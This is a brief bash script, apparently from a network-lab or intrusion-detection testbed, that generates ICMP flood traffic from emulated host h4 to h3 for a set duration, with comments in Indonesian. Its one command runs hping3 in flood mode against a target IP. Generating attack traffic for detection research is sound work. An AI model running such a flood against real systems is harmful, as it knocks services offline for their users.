#!/usr/bin/env bash
# ICMP Flood dari h4 ke h3. Pemakaian: SESSION_ID=<id> ./traffic/gen_icmp_flood.sh [durasi=60]
set -euo pipefail
source "$(dirname "$0")/_lib.sh"
run_attack icmp_flood "${1:-60}" h4 hping3 --icmp --flood -d 1000 "$TARGET_IP"
